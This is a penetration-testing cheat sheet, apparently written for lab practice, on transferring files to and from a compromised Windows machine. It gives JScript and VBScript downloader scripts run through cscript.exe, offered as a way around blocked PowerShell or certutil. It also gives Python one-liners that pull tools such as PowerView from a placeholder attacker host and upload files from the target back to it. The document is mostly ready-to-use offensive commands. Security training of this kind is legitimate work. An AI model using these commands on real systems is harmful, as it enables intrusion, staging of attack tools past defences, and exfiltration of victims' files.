# Transferring Files with Code (Windows)

> **Quick Placeholder Guide (Change these values for your lab):**
> - `<ATTACK_IP>`: Your Kali VPN (`tun0`) IP address (e.g., `10.10.14.2`).
> - `<PORT>`: Your Kali web/upload server port (e.g., `8000`).
> - `<REMOTE_FILE>`: Name of the file hosted on your Kali machine (e.g., `PowerView.ps1`).
> - `<LOCAL_FILE>`: File path or output name on the target Windows machine (e.g., `PowerView.ps1`).

---

## 1. JavaScript (`wget.js` + `cscript.exe`)
**How to Use:** Windows includes `cscript.exe` by default, which can run JavaScript files to download tools when PowerShell or `certutil` is blocked. Create `wget.js` on the target Windows machine, then run it from `cmd.exe` or PowerShell.

**Step 1 — Save this code as `wget.js` on Target Windows:**
~~~javascript
var WinHttpReq = new ActiveXObject("WinHttp.WinHttpRequest.5.1");
WinHttpReq.Open("GET", WScript.Arguments(0), /*async=*/false);
WinHttpReq.Send();
BinStream = new ActiveXObject("ADODB.Stream");
BinStream.Type = 1;
BinStream.Open();
BinStream.Write(WinHttpReq.ResponseBody);
BinStream.SaveToFile(WScript.Arguments(1));
~~~

**Step 2 — Run `wget.js` via `cscript.exe` (Target Windows):**
~~~cmd
cscript.exe /nologo wget.js http://<ATTACK_IP>:<PORT>/<REMOTE_FILE> <LOCAL_FILE>
~~~

---

## 2. VBScript (`wget.vbs` + `cscript.exe`)
**How to Use:** VBScript is built into every Windows version. Save the script below as `wget.vbs` on the target Windows machine and execute it with `cscript.exe` to download files.

**Step 1 — Save this code as `wget.vbs` on Target Windows:**
~~~vbscript
dim xHttp: Set xHttp = createobject("Microsoft.XMLHTTP")
dim bStrm: Set bStrm = createobject("Adodb.Stream")
xHttp.Open "GET", WScript.Arguments.Item(0), False
xHttp.Send

with bStrm
    .type = 1
    .open
    .write xHttp.responseBody
    .savetofile WScript.Arguments.Item(1), 2
end with
~~~

**Step 2 — Run `wget.vbs` via `cscript.exe` (Target Windows):**
~~~cmd
cscript.exe /nologo wget.vbs http://<ATTACK_IP>:<PORT>/<REMOTE_FILE> <LOCAL_FILE>
~~~

---

## 3. Python 3 (Cross-Platform Download & Upload)
**How to Use:** If Python 3 is installed on the target Windows machine, you can download or upload files using the exact same one-liners as Linux.

> **Note:** In Windows `cmd.exe`, using double quotes (`"`) on the outside and single quotes (`'`) on the inside prevents syntax errors. The commands below are formatted specifically for Windows `cmd.exe`.

**Download File (Kali to Target Windows):**
~~~cmd
python3 -c "import urllib.request;urllib.request.urlretrieve('http://<ATTACK_IP>:<PORT>/<REMOTE_FILE>', '<LOCAL_FILE>')"
~~~

**Upload File (Target Windows to Kali):**
~~~cmd
python3 -c "import requests;requests.post('http://<ATTACK_IP>:8000/upload',files={'files':open('<LOCAL_FILE>','rb')})"
~~~
